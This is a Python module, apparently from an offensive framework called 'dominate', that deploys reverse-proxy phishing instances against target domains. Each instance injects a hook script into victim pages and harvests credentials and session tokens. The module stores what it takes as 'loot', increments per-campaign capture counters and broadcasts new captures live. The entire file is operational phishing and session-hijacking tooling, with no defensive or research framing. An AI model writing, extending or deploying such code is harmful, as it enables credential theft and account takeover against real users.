"""
Hooklet deployer — manages lifecycle of hooklet proxy instances.
Starts/stops reverse proxy processes for each active hooklet.
"""

from __future__ import annotations

import asyncio
import logging
from datetime import datetime, timezone

import uvicorn

from server.config import get_settings
from server.models import AsyncSessionLocal
from server.models.hooklet import Hooklet
from server.models.loot import Loot

logger = logging.getLogger("dominate.hooklet.deployer")

settings = get_settings()


class HookletDeployer:
    """Singleton managing all active hooklet proxy instances."""

    def __init__(self):
        self._instances: dict[str, dict] = {}

    @property
    def active_count(self) -> int:
        return len(self._instances)

    def is_running(self, hooklet_id: str) -> bool:
        return hooklet_id in self._instances

    async def deploy(self, hooklet: Hooklet) -> bool:
        """Deploy a hooklet — start its reverse proxy."""
        if hooklet.id in self._instances:
            logger.warning("Hooklet %s already running", hooklet.id)
            return False

        if hooklet.type != "proxy":
            logger.info("Hooklet %s is type '%s', no proxy to deploy", hooklet.id, hooklet.type)
            hooklet.status = "active"
            return True

        from hooklet_engine.proxy.reverse_proxy import HookletProxy

        config = hooklet.config or {}
        capture = config.get("capture", {})

        hook_config = config.get("hook", {})
        hook_url = hook_config.get("hook_url", f"http://{settings.HOST}:{settings.PORT}/hook/hook.min.js")

        port = hooklet.port or self._next_port()

        proxy = HookletProxy(
            hooklet_id=hooklet.id,
            target_domains=hooklet.target_domains or [],
            hook_url=hook_url,
            credential_selectors=capture.get("credentials", []),
            token_rules=capture.get("tokens", []),
            phishing_domain=hooklet.phishing_domain,
            on_loot=self._make_loot_handler(hooklet.id),
            port=port,
        )

        server_config = uvicorn.Config(
            app=proxy.app,
            host="0.0.0.0",
            port=port,
            log_level="warning",
        )
        server = uvicorn.Server(server_config)

        task = asyncio.create_task(server.serve())

        self._instances[hooklet.id] = {
            "proxy": proxy,
            "server": server,
            "task": task,
            "port": port,
        }

        hooklet.port = port
        hooklet.status = "running"
        hooklet.deployed_at = datetime.now(timezone.utc)

        logger.info("Hooklet %s deployed on port %d → %s", hooklet.name, port, hooklet.target_domains)
        return True

    async def undeploy(self, hooklet_id: str) -> bool:
        """Stop a running hooklet proxy."""
        instance = self._instances.pop(hooklet_id, None)
        if not instance:
            return False

        server = instance["server"]
        server.should_exit = True

        task = instance["task"]
        try:
            await asyncio.wait_for(task, timeout=5.0)
        except (asyncio.TimeoutError, asyncio.CancelledError):
            task.cancel()

        logger.info("Hooklet %s undeployed", hooklet_id)
        return True

    async def undeploy_all(self) -> int:
        """Stop all running hooklets."""
        ids = list(self._instances.keys())
        count = 0
        for hid in ids:
            if await self.undeploy(hid):
                count += 1
        return count

    def get_status(self, hooklet_id: str) -> dict | None:
        inst = self._instances.get(hooklet_id)
        if not inst:
            return None
        return {
            "hooklet_id": hooklet_id,
            "port": inst["port"],
            "running": not inst["task"].done(),
        }

    def _next_port(self) -> int:
        """Allocate the next available port starting from 9000."""
        used = {inst["port"] for inst in self._instances.values()}
        port = 9000
        while port in used:
            port += 1
        return port

    def _make_loot_handler(self, hooklet_id: str):
        async def handler(loot_data: dict):
            async with AsyncSessionLocal() as db:
                loot = Loot(
                    session_id="proxy-capture",
                    category=loot_data.get("type", "credential"),
                    source=f"proxy:{hooklet_id[:8]}",
                    data=loot_data,
                )
                db.add(loot)

                from sqlalchemy import update
                if loot_data.get("type") == "credential":
                    await db.execute(
                        update(Hooklet)
                        .where(Hooklet.id == hooklet_id)
                        .values(creds_captured=Hooklet.creds_captured + 1)
                    )
                elif loot_data.get("type") == "token":
                    await db.execute(
                        update(Hooklet)
                        .where(Hooklet.id == hooklet_id)
                        .values(tokens_captured=Hooklet.tokens_captured + 1)
                    )

                await db.commit()

                from server.core.ws_handler import ws_handler
                await ws_handler.broadcast({
                    "type": "loot_new",
                    "data": {
                        "category": loot_data.get("type"),
                        "source": "hooklet_proxy",
                        "hooklet_id": hooklet_id,
                    },
                })

        return handler


hooklet_deployer = HookletDeployer()
